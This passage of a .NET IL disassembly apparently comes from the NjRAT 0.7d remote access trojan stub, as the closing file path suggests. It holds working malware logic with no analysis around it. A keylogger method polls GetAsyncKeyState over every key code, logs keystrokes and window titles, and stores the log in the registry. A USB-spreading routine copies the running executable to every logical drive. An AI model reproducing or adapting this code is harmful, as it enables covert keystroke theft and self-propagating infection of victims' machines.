      IL_0078:  stloc.s    exception
      IL_007a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_007f:  nop
      IL_0080:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0085:  leave.s    IL_0087

    }  // end handler
    IL_0087:  nop
    IL_0088:  ldarg.0
    IL_0089:  conv.ovf.i4.un
    IL_008a:  stloc.s    V_9
    IL_008c:  ldloca.s   V_9
    IL_008e:  constrained. [System.Windows.Forms]System.Windows.Forms.Keys
    IL_0094:  callvirt   instance string [mscorlib]System.Enum::ToString()
    IL_0099:  stloc.0
    IL_009a:  br.s       IL_009c

    IL_009c:  ldloc.0
    IL_009d:  ret
  } // end of method kl::VKCodeToUnicode

  .method public instance void  WRK() cil managed
  {
    // Code size       351 (0x15f)
    .maxstack  5
    .locals init ([0] int32 num,
             [1] int32 a,
             [2] bool V_2,
             [3] valuetype [System.Windows.Forms]System.Windows.Forms.Keys k,
             [4] string str,
             [5] bool V_5,
             [6] bool V_6,
             [7] bool V_7,
             [8] int32 num3,
             [9] bool V_9,
             [10] bool V_10,
             [11] class [mscorlib]System.Exception exception1,
             [12] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  ldarg.0
    IL_0003:  ldfld      string j.kl::vn
    IL_0008:  ldstr      ""
    IL_000d:  call       object j.OK::GTV(string,
                                          object)
    IL_0012:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
    IL_0017:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(object)
    IL_001c:  stfld      string j.kl::Logs
    .try
    {
      IL_0021:  nop
      IL_0022:  ldc.i4.0
      IL_0023:  stloc.0
      IL_0024:  br         IL_0133

      IL_0029:  ldloc.0
      IL_002a:  ldc.i4.1
      IL_002b:  add.ovf
      IL_002c:  stloc.0
      IL_002d:  ldc.i4.0
      IL_002e:  stloc.1
      IL_002f:  nop
      IL_0030:  ldloc.1
      IL_0031:  call       int16 j.kl::GetAsyncKeyState(int32)
      IL_0036:  ldc.i4     0xffff8001
      IL_003b:  ceq
      IL_003d:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_0042:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Keyboard [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer::get_Keyboard()
      IL_0047:  callvirt   instance bool [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Keyboard::get_CtrlKeyDown()
      IL_004c:  ldc.i4.0
      IL_004d:  ceq
      IL_004f:  and
      IL_0050:  stloc.2
      IL_0051:  ldloc.2
      IL_0052:  brfalse.s  IL_00a3

      IL_0054:  ldloc.1
      IL_0055:  stloc.3
      IL_0056:  ldarg.0
      IL_0057:  ldloc.3
      IL_0058:  call       instance string j.kl::Fix(valuetype [System.Windows.Forms]System.Windows.Forms.Keys)
      IL_005d:  stloc.s    str
      IL_005f:  ldloc.s    str
      IL_0061:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0066:  ldc.i4.0
      IL_0067:  cgt
      IL_0069:  stloc.s    V_5
      IL_006b:  ldloc.s    V_5
      IL_006d:  brfalse.s  IL_009a

      IL_006f:  ldarg.0
      IL_0070:  ldarg.0
      IL_0071:  ldfld      string j.kl::Logs
      IL_0076:  ldarg.0
      IL_0077:  call       instance string j.kl::AV()
      IL_007c:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0081:  stfld      string j.kl::Logs
      IL_0086:  ldarg.0
      IL_0087:  ldarg.0
      IL_0088:  ldfld      string j.kl::Logs
      IL_008d:  ldloc.s    str
      IL_008f:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0094:  stfld      string j.kl::Logs
      IL_0099:  nop
      IL_009a:  nop
      IL_009b:  ldarg.0
      IL_009c:  ldloc.3
      IL_009d:  stfld      valuetype [System.Windows.Forms]System.Windows.Forms.Keys j.kl::lastKey
      IL_00a2:  nop
      IL_00a3:  nop
      IL_00a4:  ldloc.1
      IL_00a5:  ldc.i4.1
      IL_00a6:  add.ovf
      IL_00a7:  stloc.1
      IL_00a8:  nop
      IL_00a9:  ldloc.1
      IL_00aa:  ldc.i4     0xff
      IL_00af:  cgt
      IL_00b1:  ldc.i4.0
      IL_00b2:  ceq
      IL_00b4:  stloc.s    V_6
      IL_00b6:  ldloc.s    V_6
      IL_00b8:  brtrue     IL_002f

      IL_00bd:  ldloc.0
      IL_00be:  ldc.i4     0x3e8
      IL_00c3:  ceq
      IL_00c5:  stloc.s    V_7
      IL_00c7:  ldloc.s    V_7
      IL_00c9:  brfalse.s  IL_012a

      IL_00cb:  ldc.i4.0
      IL_00cc:  stloc.0
      IL_00cd:  ldstr      "[klen]"
      IL_00d2:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToInteger(string)
      IL_00d7:  ldc.i4     0x400
      IL_00dc:  mul.ovf
      IL_00dd:  stloc.s    num3
      IL_00df:  ldarg.0
      IL_00e0:  ldfld      string j.kl::Logs
      IL_00e5:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_00ea:  ldloc.s    num3
      IL_00ec:  cgt
      IL_00ee:  stloc.s    V_9
      IL_00f0:  ldloc.s    V_9
      IL_00f2:  brfalse.s  IL_0115

      IL_00f4:  ldarg.0
      IL_00f5:  ldarg.0
      IL_00f6:  ldfld      string j.kl::Logs
      IL_00fb:  ldc.i4.0
      IL_00fc:  ldarg.0
      IL_00fd:  ldfld      string j.kl::Logs
      IL_0102:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0107:  ldloc.s    num3
      IL_0109:  sub.ovf
      IL_010a:  callvirt   instance string [mscorlib]System.String::Remove(int32,
                                                                           int32)
      IL_010f:  stfld      string j.kl::Logs
      IL_0114:  nop
      IL_0115:  nop
      IL_0116:  ldarg.0
      IL_0117:  ldfld      string j.kl::vn
      IL_011c:  ldarg.0
      IL_011d:  ldfld      string j.kl::Logs
      IL_0122:  ldc.i4.1
      IL_0123:  call       bool j.OK::STV(string,
                                          object,
                                          valuetype [mscorlib]Microsoft.Win32.RegistryValueKind)
      IL_0128:  pop
      IL_0129:  nop
      IL_012a:  nop
      IL_012b:  ldc.i4.1
      IL_012c:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_0131:  nop
      IL_0132:  nop
      IL_0133:  ldc.i4.1
      IL_0134:  stloc.s    V_10
      IL_0136:  br         IL_0029

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_013b:  dup
      IL_013c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0141:  stloc.s    exception1
      IL_0143:  nop
      IL_0144:  ldloc.s    exception1
      IL_0146:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_014b:  nop
      IL_014c:  ldloc.s    exception1
      IL_014e:  stloc.s    exception
      IL_0150:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0155:  nop
      IL_0156:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_015b:  leave.s    IL_015d

    }  // end handler
    IL_015d:  nop
    IL_015e:  ret
  } // end of method kl::WRK

} // end of class j.kl

.class public auto ansi j.A
       extends [mscorlib]System.Object
{
  .method public specialname rtspecialname 
          instance void  .ctor() cil managed
  {
    // Code size       7 (0x7)
    .maxstack  8
    IL_0000:  ldarg.0
    IL_0001:  call       instance void [mscorlib]System.Object::.ctor()
    IL_0006:  ret
  } // end of method A::.ctor

  .method public static void  main() cil managed
  {
    .entrypoint
    .custom instance void [mscorlib]System.STAThreadAttribute::.ctor() = ( 01 00 00 00 ) 
    // Code size       8 (0x8)
    .maxstack  8
    IL_0000:  nop
    IL_0001:  call       void j.OK::ko()
    IL_0006:  nop
    IL_0007:  ret
  } // end of method A::main

} // end of class j.A

.class public auto ansi spredusb
       extends [mscorlib]System.Object
{
  .method public specialname rtspecialname 
          instance void  .ctor() cil managed
  {
    // Code size       7 (0x7)
    .maxstack  8
    IL_0000:  ldarg.0
    IL_0001:  call       instance void [mscorlib]System.Object::.ctor()
    IL_0006:  ret
  } // end of method spredusb::.ctor

  .method public static void  Start() cil managed
  {
    // Code size       130 (0x82)
    .maxstack  3
    .locals init ([0] string drivers,
             [1] string[] driver,
             [2] string[] V_2,
             [3] int32 V_3,
             [4] bool V_4,
             [5] bool V_5)
    IL_0000:  nop
    IL_0001:  call       class My.MyComputer My.MyProject::get_Computer()
    IL_0006:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_FileSystem()
    IL_000b:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.SpecialDirectoriesProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy::get_SpecialDirectories()
    IL_0010:  callvirt   instance string [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.SpecialDirectoriesProxy::get_ProgramFiles()
    IL_0015:  stloc.0
    IL_0016:  call       string[] [mscorlib]System.IO.Directory::GetLogicalDrives()
    IL_001b:  stloc.1
    IL_001c:  ldloc.1
    IL_001d:  stloc.2
    IL_001e:  ldc.i4.0
    IL_001f:  stloc.3
    IL_0020:  br.s       IL_0075

    IL_0022:  ldloc.2
    IL_0023:  ldloc.3
    IL_0024:  ldelem.ref
    IL_0025:  stloc.0
    .try
    {
      IL_0026:  nop
      IL_0027:  ldloc.0
      IL_0028:  ldsfld     string j.OK::RG
      IL_002d:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0032:  call       bool [mscorlib]System.IO.File::Exists(string)
      IL_0037:  ldc.i4.0
      IL_0038:  ceq
      IL_003a:  stloc.s    V_4
      IL_003c:  ldloc.s    V_4
      IL_003e:  brfalse.s  IL_005e

      IL_0040:  call       class [mscorlib]System.Reflection.Assembly [mscorlib]System.Reflection.Assembly::GetExecutingAssembly()
      IL_0045:  callvirt   instance string [mscorlib]System.Reflection.Assembly::get_Location()
      IL_004a:  ldloc.0
      IL_004b:  ldsfld     string j.OK::RG
      IL_0050:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0055:  call       void [mscorlib]System.IO.File::Copy(string,
                                                               string)
      IL_005a:  nop
      IL_005b:  nop
      IL_005c:  br.s       IL_0060

      IL_005e:  nop
      IL_005f:  nop
      IL_0060:  leave.s    IL_006f

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0062:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0067:  nop
      IL_0068:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_006d:  leave.s    IL_006f

    }  // end handler
    IL_006f:  nop
    IL_0070:  nop
    IL_0071:  ldloc.3
    IL_0072:  ldc.i4.1
    IL_0073:  add.ovf
    IL_0074:  stloc.3
    IL_0075:  ldloc.3
    IL_0076:  ldloc.2
    IL_0077:  ldlen
    IL_0078:  conv.i4
    IL_0079:  clt
    IL_007b:  stloc.s    V_5
    IL_007d:  ldloc.s    V_5
    IL_007f:  brtrue.s   IL_0022

    IL_0081:  ret
  } // end of method spredusb::Start

} // end of class spredusb

.class private auto ansi sealed '<PrivateImplementationDetails>'
       extends [mscorlib]System.Object
{
  .custom instance void [mscorlib]System.Runtime.CompilerServices.CompilerGeneratedAttribute::.ctor() = ( 01 00 00 00 ) 
  .method assembly static uint32  ComputeStringHash(string s) cil managed
  {
    // Code size       48 (0x30)
    .maxstack  2
    .locals init (uint32 V_0,
             int32 V_1)
    IL_0000:  ldc.i4     0x811c9dc5
    IL_0005:  stloc.0
    IL_0006:  ldarg.0
    IL_0007:  brfalse.s  IL_002e

    IL_0009:  ldc.i4.0
    IL_000a:  stloc.1
    IL_000b:  br.s       IL_0021

    IL_000d:  ldarg.0
    IL_000e:  ldloc.1
    IL_000f:  callvirt   instance char [mscorlib]System.String::get_Chars(int32)
    IL_0014:  ldloc.0
    IL_0015:  xor
    IL_0016:  ldc.i4     0x1000193
    IL_001b:  mul
    IL_001c:  stloc.0
    IL_001d:  ldloc.1
    IL_001e:  ldc.i4.1
    IL_001f:  add
    IL_0020:  stloc.1
    IL_0021:  ldloc.1
    IL_0022:  ldarg.0
    IL_0023:  callvirt   instance int32 [mscorlib]System.String::get_Length()
    IL_0028:  bge.s      IL_002c

    IL_002a:  br.s       IL_000d

    IL_002c:  br.s       IL_002e

    IL_002e:  ldloc.0
    IL_002f:  ret
  } // end of method '<PrivateImplementationDetails>'::ComputeStringHash

} // end of class '<PrivateImplementationDetails>'


// =============================================================

// *********** DISASSEMBLY COMPLETE ***********************
// WARNING: Created Win32 resource file C:\Users\HMJ\Documents\Visual Studio 2017\RAT-NjRat-0.7d-modded-source-code-master\SRC - NjRAT 0.7D\NjRAT\bin\Debug\Stub\Stub.res
